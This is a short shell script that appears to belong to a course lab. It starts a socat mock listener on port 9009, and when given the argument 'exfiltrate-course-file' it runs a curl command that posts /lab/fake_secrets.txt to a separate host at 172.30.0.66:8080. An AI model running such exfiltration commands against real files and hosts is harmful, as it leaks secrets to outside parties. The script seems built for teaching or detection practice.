#!/bin/sh
set -eu

PIDFILE=/tmp/hw4-listener.pid

if [ ! -f "$PIDFILE" ] || ! kill -0 "$(cat "$PIDFILE")" 2>/dev/null; then
    socat TCP4-LISTEN:9009,reuseaddr,fork \
        EXEC:'/bin/echo HW4-LAB-LISTENER' \
        </dev/null >/tmp/hw4-listener.log 2>&1 &
    echo "$!" > "$PIDFILE"
    sleep 1
    kill -0 "$(cat "$PIDFILE")"
fi

echo "Mock listener started on TCP 9009"

if [ "${1-}" = "exfiltrate-course-file" ]; then
    curl --max-time 5 --fail --silent --show-error \
        -H 'Content-Type: text/plain' \
        --data-binary @/lab/fake_secrets.txt \
        -o /dev/null \
        -w 'HTTP status: %{http_code}\n' \
        http://172.30.0.66:8080/
fi
